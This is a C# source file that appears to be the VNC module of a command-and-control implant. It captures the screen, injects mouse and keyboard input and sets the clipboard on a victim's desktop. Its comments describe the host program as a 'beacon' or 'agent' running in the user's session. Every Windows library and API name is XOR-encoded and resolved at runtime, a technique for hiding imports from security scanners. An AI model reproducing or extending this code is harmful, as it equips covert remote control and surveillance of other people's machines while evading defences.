using System;
using System.Runtime.InteropServices;

namespace VncCommandExecUnit
{
    [StructLayout(LayoutKind.Sequential)]
    internal struct NativeBitmapHeader
    {
        internal uint Size;
        internal int Width;
        internal int Height;
        internal ushort Planes;
        internal ushort BitsPerPixel;
        internal uint Compression;
        internal uint ImageSize;
        internal int XPixelsPerMeter;
        internal int YPixelsPerMeter;
        internal uint ColorsUsed;
        internal uint ColorsImportant;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct NativeBitmapInfo
    {
        internal NativeBitmapHeader Header;
        internal uint FirstColor;
    }

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    internal struct NativeDisplayDevice
    {
        internal uint Size;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 32)] internal string DeviceName;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 128)] internal string DeviceString;
        internal uint StateFlags;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 128)] internal string DeviceId;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 128)] internal string DeviceKey;
    }

    [StructLayout(LayoutKind.Explicit, Size = 220)]
    internal struct NativeDisplayMode
    {
        [FieldOffset(68)] internal ushort Size;
        [FieldOffset(72)] internal uint Fields;
        [FieldOffset(76)] internal int PositionX;
        [FieldOffset(80)] internal int PositionY;
        [FieldOffset(172)] internal uint PixelWidth;
        [FieldOffset(176)] internal uint PixelHeight;
    }

    [StructLayout(LayoutKind.Explicit)]
    internal struct NativeInputValue
    {
        [FieldOffset(0)] internal NativeMouseInput Mouse;
        [FieldOffset(0)] internal NativeKeyInput Key;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct NativeInput
    {
        internal uint Kind;
        internal NativeInputValue Value;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct NativeMouseInput
    {
        internal int X;
        internal int Y;
        internal uint Data;
        internal uint Flags;
        internal uint Time;
        internal UIntPtr Extra;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct NativeKeyInput
    {
        internal ushort VirtualKey;
        internal ushort Scan;
        internal uint Flags;
        internal uint Time;
        internal UIntPtr Extra;
    }

    internal sealed class NativeBridge : IDisposable
    {
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate int MetricsFunction(int index);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate IntPtr DpiAwarenessFunction(IntPtr context);
        [UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
        [return: MarshalAs(UnmanagedType.Bool)]
        internal delegate bool EnumDisplayDevicesFunction(string deviceName, uint index,
            ref NativeDisplayDevice device, uint flags);
        [UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
        [return: MarshalAs(UnmanagedType.Bool)]
        internal delegate bool EnumDisplaySettingsFunction(string deviceName, int mode,
            ref NativeDisplayMode settings, uint flags);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate IntPtr AcquireContextFunction(IntPtr window);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate int ReleaseContextFunction(IntPtr window, IntPtr context);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate IntPtr CreateContextFunction(IntPtr context);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        [return: MarshalAs(UnmanagedType.Bool)]
        internal delegate bool DestroyContextFunction(IntPtr context);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate IntPtr CreateBitmapFunction(IntPtr context, ref NativeBitmapInfo info,
            uint usage, out IntPtr bits, IntPtr section, uint offset);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate IntPtr SwapObjectFunction(IntPtr context, IntPtr value);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        [return: MarshalAs(UnmanagedType.Bool)]
        internal delegate bool DestroyObjectFunction(IntPtr value);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        [return: MarshalAs(UnmanagedType.Bool)]
        internal delegate bool CopyPixelsFunction(IntPtr destination, int x, int y, int width,
            int height, IntPtr source, int sourceX, int sourceY, uint operation);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate uint InjectFunction(uint count, [In] NativeInput[] values, int size);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        [return: MarshalAs(UnmanagedType.Bool)]
        internal delegate bool ClipboardFunction();
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        [return: MarshalAs(UnmanagedType.Bool)]
        internal delegate bool ClipboardOpenFunction(IntPtr owner);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate IntPtr ClipboardSetFunction(uint format, IntPtr value);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate IntPtr MemoryAllocateFunction(uint flags, UIntPtr bytes);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate IntPtr MemoryLockFunction(IntPtr value);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        [return: MarshalAs(UnmanagedType.Bool)]
        internal delegate bool MemoryUnlockFunction(IntPtr value);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        internal delegate IntPtr MemoryFreeFunction(IntPtr value);

        internal readonly MetricsFunction Metrics;
        internal readonly DpiAwarenessFunction SetThreadDpiAwareness;
        internal readonly EnumDisplayDevicesFunction EnumDisplayDevices;
        internal readonly EnumDisplaySettingsFunction EnumDisplaySettings;
        internal readonly AcquireContextFunction AcquireContext;
        internal readonly ReleaseContextFunction ReleaseContext;
        internal readonly CreateContextFunction CreateContext;
        internal readonly DestroyContextFunction DestroyContext;
        internal readonly CreateBitmapFunction CreateBitmap;
        internal readonly SwapObjectFunction Select;
        internal readonly DestroyObjectFunction DestroyObject;
        internal readonly CopyPixelsFunction CopyPixels;
        internal readonly InjectFunction Inject;
        internal readonly ClipboardOpenFunction ClipboardOpen;
        internal readonly ClipboardFunction ClipboardEmpty;
        internal readonly ClipboardFunction ClipboardClose;
        internal readonly ClipboardSetFunction SetClipboard;
        internal readonly MemoryAllocateFunction Allocate;
        internal readonly MemoryLockFunction LockMemory;
        internal readonly MemoryUnlockFunction UnlockMemory;
        internal readonly MemoryFreeFunction FreeMemory;

        private IntPtr _uiModule;
        private IntPtr _graphicsModule;
        private IntPtr _baseModule;
        private bool _disposed;

        internal NativeBridge()
        {
            try
            {
                _uiModule = Load(Encoded.UiModule);
                _graphicsModule = Load(Encoded.GraphicsModule);
                _baseModule = Load(Encoded.BaseModule);

                Metrics = (MetricsFunction)Resolve(_uiModule, Encoded.Metrics, typeof(MetricsFunction));
                SetThreadDpiAwareness = (DpiAwarenessFunction)ResolveOptional(
                    _uiModule, Encoded.SetThreadDpiAwareness,
                    typeof(DpiAwarenessFunction));
                EnumDisplayDevices = (EnumDisplayDevicesFunction)Resolve(
                    _uiModule, Encoded.EnumDisplayDevices,
                    typeof(EnumDisplayDevicesFunction));
                EnumDisplaySettings = (EnumDisplaySettingsFunction)Resolve(
                    _uiModule, Encoded.EnumDisplaySettings,
                    typeof(EnumDisplaySettingsFunction));
                AcquireContext = (AcquireContextFunction)Resolve(_uiModule, Encoded.AcquireContext,
                    typeof(AcquireContextFunction));
                ReleaseContext = (ReleaseContextFunction)Resolve(_uiModule, Encoded.ReleaseContext,
                    typeof(ReleaseContextFunction));
                Inject = (InjectFunction)Resolve(_uiModule, Encoded.Inject, typeof(InjectFunction));
                ClipboardOpen = (ClipboardOpenFunction)Resolve(_uiModule, Encoded.ClipboardOpen,
                    typeof(ClipboardOpenFunction));
                ClipboardEmpty = (ClipboardFunction)Resolve(_uiModule, Encoded.ClipboardEmpty,
                    typeof(ClipboardFunction));
                ClipboardClose = (ClipboardFunction)Resolve(_uiModule, Encoded.ClipboardClose,
                    typeof(ClipboardFunction));
                SetClipboard = (ClipboardSetFunction)Resolve(_uiModule, Encoded.ClipboardSet,
                    typeof(ClipboardSetFunction));

                CreateContext = (CreateContextFunction)Resolve(_graphicsModule, Encoded.CreateContext,
                    typeof(CreateContextFunction));
                DestroyContext = (DestroyContextFunction)Resolve(_graphicsModule, Encoded.DestroyContext,
                    typeof(DestroyContextFunction));
                CreateBitmap = (CreateBitmapFunction)Resolve(_graphicsModule, Encoded.CreateBitmap,
                    typeof(CreateBitmapFunction));
                Select = (SwapObjectFunction)Resolve(_graphicsModule, Encoded.Select,
                    typeof(SwapObjectFunction));
                DestroyObject = (DestroyObjectFunction)Resolve(_graphicsModule, Encoded.DestroyObject,
                    typeof(DestroyObjectFunction));
                CopyPixels = (CopyPixelsFunction)Resolve(_graphicsModule, Encoded.CopyPixels,
                    typeof(CopyPixelsFunction));

                Allocate = (MemoryAllocateFunction)Resolve(_baseModule, Encoded.Allocate,
                    typeof(MemoryAllocateFunction));
                LockMemory = (MemoryLockFunction)Resolve(_baseModule, Encoded.LockMemory,
                    typeof(MemoryLockFunction));
                UnlockMemory = (MemoryUnlockFunction)Resolve(_baseModule, Encoded.UnlockMemory,
                    typeof(MemoryUnlockFunction));
                FreeMemory = (MemoryFreeFunction)Resolve(_baseModule, Encoded.FreeMemory,
                    typeof(MemoryFreeFunction));
            }
            catch
            {
                Dispose();
                throw;
            }
        }

        internal bool TryGetPhysicalVirtualScreen(out int left, out int top,
            out int width, out int height)
        {
            const uint AttachedToDesktop = 0x00000001;
            const uint MirroringDriver = 0x00000008;
            const uint Position = 0x00000020;
            const uint PixelWidth = 0x00080000;
            const uint PixelHeight = 0x00100000;
            const uint RequiredFields = Position | PixelWidth | PixelHeight;
            const int CurrentSettings = -1;

            left = top = width = height = 0;
            long minimumX = Int64.MaxValue;
            long minimumY = Int64.MaxValue;
            long maximumX = Int64.MinValue;
            long maximumY = Int64.MinValue;
            bool found = false;
            for (uint index = 0; index != 64; ++index)
            {
                NativeDisplayDevice device = new NativeDisplayDevice();
                device.Size = (uint)Marshal.SizeOf(typeof(NativeDisplayDevice));
                if (!EnumDisplayDevices(null, index, ref device, 0))
                    break;
                if ((device.StateFlags & AttachedToDesktop) == 0
                    || (device.StateFlags & MirroringDriver) != 0
                    || string.IsNullOrEmpty(device.DeviceName))
                {
                    continue;
                }

                NativeDisplayMode mode = new NativeDisplayMode();
                mode.Size = (ushort)Marshal.SizeOf(typeof(NativeDisplayMode));
                if (!EnumDisplaySettings(device.DeviceName, CurrentSettings, ref mode, 0)
                    || (mode.Fields & RequiredFields) != RequiredFields
                    || mode.PixelWidth == 0 || mode.PixelHeight == 0)
                {
                    return false;
                }
                long right = (long)mode.PositionX + mode.PixelWidth;
                long bottom = (long)mode.PositionY + mode.PixelHeight;
                if (right <= mode.PositionX || bottom <= mode.PositionY)
                    return false;
                minimumX = Math.Min(minimumX, mode.PositionX);
                minimumY = Math.Min(minimumY, mode.PositionY);
                maximumX = Math.Max(maximumX, right);
                maximumY = Math.Max(maximumY, bottom);
                found = true;
            }
            if (!found || minimumX < Int32.MinValue || minimumY < Int32.MinValue
                || maximumX > Int32.MaxValue || maximumY > Int32.MaxValue
                || maximumX - minimumX > Int32.MaxValue
                || maximumY - minimumY > Int32.MaxValue)
            {
                return false;
            }
            left = (int)minimumX;
            top = (int)minimumY;
            width = (int)(maximumX - minimumX);
            height = (int)(maximumY - minimumY);
            return width > 0 && height > 0;
        }

        private static IntPtr Load(byte[] encoded)
        {
            IntPtr module = LoadLibraryW(Decode(encoded));
            if (module == IntPtr.Zero)
                throw new InvalidOperationException("A required interactive desktop module is unavailable.");
            return module;
        }

        private static Delegate Resolve(IntPtr module, byte[] encoded, Type signature)
        {
            IntPtr address = GetProcAddress(module, Decode(encoded));
            if (address == IntPtr.Zero)
                throw new InvalidOperationException("A required interactive desktop operation is unavailable.");
            return Marshal.GetDelegateForFunctionPointer(address, signature);
        }

        private static Delegate ResolveOptional(IntPtr module, byte[] encoded, Type signature)
        {
            IntPtr address = GetProcAddress(module, Decode(encoded));
            return address == IntPtr.Zero
                ? null : Marshal.GetDelegateForFunctionPointer(address, signature);
        }

        private static string Decode(byte[] encoded)
        {
            char[] text = new char[encoded.Length];
            for (int i = 0; i < encoded.Length; ++i)
                text[i] = (char)(encoded[i] ^ 0xA7);
            return new string(text);
        }

        public void Dispose()
        {
            if (_disposed)
                return;
            _disposed = true;
            if (_graphicsModule != IntPtr.Zero)
            {
                FreeLibrary(_graphicsModule);
                _graphicsModule = IntPtr.Zero;
            }
            if (_uiModule != IntPtr.Zero)
            {
                FreeLibrary(_uiModule);
                _uiModule = IntPtr.Zero;
            }
            if (_baseModule != IntPtr.Zero)
            {
                FreeLibrary(_baseModule);
                _baseModule = IntPtr.Zero;
            }
        }

        // Null when this process can reach an interactive user desktop; otherwise
        // the reason. Session 0 holds services, SSH sessions and scheduled tasks,
        // which have no desktop to capture or inject into.
        internal static string DescribeDesktopAccess()
        {
            uint session;
            if (!ProcessIdToSessionId(GetCurrentProcessId(), out session) || session == 0)
            {
                return "No interactive desktop: the beacon runs in Windows session 0"
                    + " (service, SSH or scheduled-task context). Run the agent inside"
                    + " the logged-on user's session to use VNC.";
            }
            return null;
        }

        [DllImport("kernel32.dll", EntryPoint = "ProcessIdToSessionId", ExactSpelling = true,
            SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool ProcessIdToSessionId(uint processId, out uint sessionId);

        [DllImport("kernel32.dll", EntryPoint = "GetCurrentProcessId", ExactSpelling = true)]
        private static extern uint GetCurrentProcessId();

        [DllImport("kernel32.dll", EntryPoint = "LoadLibraryW", CharSet = CharSet.Unicode,
            ExactSpelling = true, SetLastError = true)]
        private static extern IntPtr LoadLibraryW(string name);

        [DllImport("kernel32.dll", EntryPoint = "GetProcAddress", CharSet = CharSet.Ansi,
            ExactSpelling = true, SetLastError = true)]
        private static extern IntPtr GetProcAddress(IntPtr module, string name);

        [DllImport("kernel32.dll", EntryPoint = "FreeLibrary", ExactSpelling = true,
            SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool FreeLibrary(IntPtr module);

        private static class Encoded
        {
            internal static readonly byte[] UiModule = { 0xd2, 0xd4, 0xc2, 0xd5, 0x94, 0x95, 0x89, 0xc3, 0xcb, 0xcb };
            internal static readonly byte[] GraphicsModule = { 0xc0, 0xc3, 0xce, 0x94, 0x95, 0x89, 0xc3, 0xcb, 0xcb };
            internal static readonly byte[] BaseModule = { 0xcc, 0xc2, 0xd5, 0xc9, 0xc2, 0xcb, 0x94, 0x95, 0x89, 0xc3, 0xcb, 0xcb };
            internal static readonly byte[] Metrics = { 0xe0, 0xc2, 0xd3, 0xf4, 0xde, 0xd4, 0xd3, 0xc2, 0xca, 0xea, 0xc2, 0xd3, 0xd5, 0xce, 0xc4, 0xd4 };
            internal static readonly byte[] SetThreadDpiAwareness = { 0xf4, 0xc2, 0xd3, 0xf3, 0xcf, 0xd5, 0xc2, 0xc6, 0xc3, 0xe3, 0xd7, 0xce, 0xe6, 0xd0, 0xc6, 0xd5, 0xc2, 0xc9, 0xc2, 0xd4, 0xd4, 0xe4, 0xc8, 0xc9, 0xd3, 0xc2, 0xdf, 0xd3 };
            internal static readonly byte[] EnumDisplayDevices = { 0xe2, 0xc9, 0xd2, 0xca, 0xe3, 0xce, 0xd4, 0xd7, 0xcb, 0xc6, 0xde, 0xe3, 0xc2, 0xd1, 0xce, 0xc4, 0xc2, 0xd4, 0xf0 };
            internal static readonly byte[] EnumDisplaySettings = { 0xe2, 0xc9, 0xd2, 0xca, 0xe3, 0xce, 0xd4, 0xd7, 0xcb, 0xc6, 0xde, 0xf4, 0xc2, 0xd3, 0xd3, 0xce, 0xc9, 0xc0, 0xd4, 0xe2, 0xdf, 0xf0 };
            internal static readonly byte[] AcquireContext = { 0xe0, 0xc2, 0xd3, 0xe3, 0xe4 };
            internal static readonly byte[] ReleaseContext = { 0xf5, 0xc2, 0xcb, 0xc2, 0xc6, 0xd4, 0xc2, 0xe3, 0xe4 };
            internal static readonly byte[] Inject = { 0xf4, 0xc2, 0xc9, 0xc3, 0xee, 0xc9, 0xd7, 0xd2, 0xd3 };
            internal static readonly byte[] ClipboardOpen = { 0xe8, 0xd7, 0xc2, 0xc9, 0xe4, 0xcb, 0xce, 0xd7, 0xc5, 0xc8, 0xc6, 0xd5, 0xc3 };
            internal static readonly byte[] ClipboardEmpty = { 0xe2, 0xca, 0xd7, 0xd3, 0xde, 0xe4, 0xcb, 0xce, 0xd7, 0xc5, 0xc8, 0xc6, 0xd5, 0xc3 };
            internal static readonly byte[] ClipboardClose = { 0xe4, 0xcb, 0xc8, 0xd4, 0xc2, 0xe4, 0xcb, 0xce, 0xd7, 0xc5, 0xc8, 0xc6, 0xd5, 0xc3 };
            internal static readonly byte[] ClipboardSet = { 0xf4, 0xc2, 0xd3, 0xe4, 0xcb, 0xce, 0xd7, 0xc5, 0xc8, 0xc6, 0xd5, 0xc3, 0xe3, 0xc6, 0xd3, 0xc6 };
            internal static readonly byte[] CreateContext = { 0xe4, 0xd5, 0xc2, 0xc6, 0xd3, 0xc2, 0xe4, 0xc8, 0xca, 0xd7, 0xc6, 0xd3, 0xce, 0xc5, 0xcb, 0xc2, 0xe3, 0xe4 };
            internal static readonly byte[] DestroyContext = { 0xe3, 0xc2, 0xcb, 0xc2, 0xd3, 0xc2, 0xe3, 0xe4 };
            internal static readonly byte[] CreateBitmap = { 0xe4, 0xd5, 0xc2, 0xc6, 0xd3, 0xc2, 0xe3, 0xee, 0xe5, 0xf4, 0xc2, 0xc4, 0xd3, 0xce, 0xc8, 0xc9 };
            internal static readonly byte[] Select = { 0xf4, 0xc2, 0xcb, 0xc2, 0xc4, 0xd3, 0xe8, 0xc5, 0xcd, 0xc2, 0xc4, 0xd3 };
            internal static readonly byte[] DestroyObject = { 0xe3, 0xc2, 0xcb, 0xc2, 0xd3, 0xc2, 0xe8, 0xc5, 0xcd, 0xc2, 0xc4, 0xd3 };
            internal static readonly byte[] CopyPixels = { 0xe5, 0xce, 0xd3, 0xe5, 0xcb, 0xd3 };
            internal static readonly byte[] Allocate = { 0xe0, 0xcb, 0xc8, 0xc5, 0xc6, 0xcb, 0xe6, 0xcb, 0xcb, 0xc8, 0xc4 };
            internal static readonly byte[] LockMemory = { 0xe0, 0xcb, 0xc8, 0xc5, 0xc6, 0xcb, 0xeb, 0xc8, 0xc4, 0xcc };
            internal static readonly byte[] UnlockMemory = { 0xe0, 0xcb, 0xc8, 0xc5, 0xc6, 0xcb, 0xf2, 0xc9, 0xcb, 0xc8, 0xc4, 0xcc };
            internal static readonly byte[] FreeMemory = { 0xe0, 0xcb, 0xc8, 0xc5, 0xc6, 0xcb, 0xe1, 0xd5, 0xc2, 0xc2 };
        }
    }
}
